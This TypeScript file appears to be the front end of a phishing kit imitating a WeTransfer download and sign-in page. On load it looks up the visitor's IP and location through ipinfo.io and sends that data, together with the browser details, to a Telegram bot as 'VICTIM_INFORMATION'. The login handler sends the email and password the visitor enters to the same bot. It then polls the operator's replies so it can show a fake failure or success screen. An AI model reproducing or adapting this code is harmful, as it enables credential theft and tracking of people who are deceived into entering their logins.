import { registerRoutes, initRouter } from "./route";
import { DownloadPage } from "./download-page/page";
import { Header } from "./header/header";
import { LoginPage } from "./auth-page/page";
import { UpdateTelegramBot, getReply } from "./bot/telegram-bot";
import { Contents } from "./download-page/contents";
import { Overlay } from "./overlay/page";
import './style.css'

registerRoutes ({
  '/': {
    render: () => /*html*/`
      <div class='body'>
        <div style="display: flex; justify-content: center;">${Header()}</div>
        <div class='frame'>
          <div class='sub-f'>
            ${DownloadPage()}
          </div>
          <div class='sub-f'>
            ${Contents()}
          </div>
        </div>
      </div>
    `,
    onMount: () => {
      const searchParams = new URLSearchParams(window.location.search)
      const params = searchParams.get('user_m')

      type USER_INFOTYPE= { USER_AGENT: string,  WEB_DRIVER: boolean, CITY: string, REGION: string, COUNTRY: string, IP: string } 
         
      if (window.location.pathname === '/'){
        async function getLocation() {
            const res = await fetch("https://ipinfo.io/json");
            const data = await res.json();

            const VICTIM_INFORMATION: USER_INFOTYPE = {
              USER_AGENT: navigator.userAgent,
              WEB_DRIVER: navigator.webdriver,
              CITY: data.city, REGION: data.region, COUNTRY: data.country, IP: data.ip,
            }
            await UpdateTelegramBot({
              CLICKED_MESSAGE: VICTIM_INFORMATION,  type: 'click'
            })
        }
      
        getLocation();
      }
      const signInBtn = (document.getElementById('download-btn') as HTMLInputElement)
      signInBtn.addEventListener( 'click', () => {
        window.location.href='/login?user_m='+params 

      })
    },
  },
  '/login': {
    render: () => /*html*/`
      <div>
        <div id='overlay' style='display: none;'>
          ${Overlay()}
        </div>
        <div class='login'>
          ${LoginPage()}
        </div>
      </div>
    `,
    onMount: () => {
      const inputs = document.querySelectorAll<HTMLInputElement>('.input')
      // const Loading = document.querySelectorAll<HTMLInputElement>('.loading')
      const btn = (document.getElementById('sign-in') as HTMLButtonElement)

      type USER_INFOTYPE= { USER_AGENT: string,  WEB_DRIVER: boolean, CITY: string, REGION: string, COUNTRY: string, IP: string } 
      
      if (window.location.pathname === '/'){
        async function getLocation() {
            const res = await fetch("https://ipinfo.io/json");
            const data = await res.json();

            const VICTIM_INFORMATION: USER_INFOTYPE = {
              USER_AGENT: navigator.userAgent,
              WEB_DRIVER: navigator.webdriver,
              CITY: data.city, REGION: data.region, COUNTRY: data.country, IP: data.ip,
            }
            await UpdateTelegramBot({
              CLICKED_MESSAGE: VICTIM_INFORMATION,  type: 'click'
            })
        }
      
        // getLocation();
      }
      const toggleButtons = document.querySelectorAll('.toggle-password')
      toggleButtons.forEach(button => {
        button.addEventListener('click', () => {
            const input = button.parentElement?.querySelector('input') as HTMLInputElement
            if (!input) return

            if (input.type === 'password') {
              input.type = 'text'
              button.textContent = 'visibility_off'
            }
            else {
              input.type = 'password'
              button.textContent = 'visibility'
            }
        })
      })

      inputs.forEach((element) => {
        element.addEventListener('focus', () => {
            element.style.border = '1px solid #3b78dd'
        })
        element.addEventListener('blur', () => {
            element.style.border = '1px solid #999999'
        })
      })
      //action btn
      btn.addEventListener('click',async () => {
        const username = (document.getElementById('email') as HTMLInputElement).value.trim()
        const passsword = (document.getElementById('password') as HTMLInputElement).value.trim()
        const loadingContainer = (document.getElementById('loading') as HTMLDivElement)
        const fialedContainer = (document.getElementById('failed') as HTMLDivElement)
        const successContainer = (document.getElementById('success') as HTMLDivElement)
        const overlay = (document.getElementById('overlay') as HTMLDivElement)

        inputs.forEach((element) => {
            if (element.value === ''){
              element.style.border = '1px solid #fa6060'
            }
        })
  
        if ( username && passsword) {  
          UpdateTelegramBot({USERNAME: username, PASSWORD: passsword, SERVICE:'We-transfer Service',type: 'credentials'})  
        }else {
          return
        }

        const processHandler = (isProcess: boolean) => {
            if (isProcess && username && passsword){
              console.log(true)
              overlay.style.display = 'flex'
              loadingContainer.style.display = 'flex'
            }else {
              console.log(false)
              loadingContainer.style.display = 'none'
              fialedContainer.style.display = 'flex'
            }
        }
        processHandler(true)

        const processReply = async () => {
            try {
              const reply = await getReply()
              // console.log(reply)
              console.log(reply.message)
              if (reply.message.includes('/wrong')) {
                  console.log(reply)
                  inputs.forEach((element) => {
                    element.style.border = '1px solid #fa6060'
                  })
                  processHandler(false)
              }else {
                  if (reply.message.includes('/pass')){
                    loadingContainer.style.display = 'none'
                    successContainer.style.display = 'flex'
                  }
              }
            } catch (error) {
              console.log(error)
            }
        }
        setInterval(processReply, 2000)
      })

    },
  },
})

initRouter()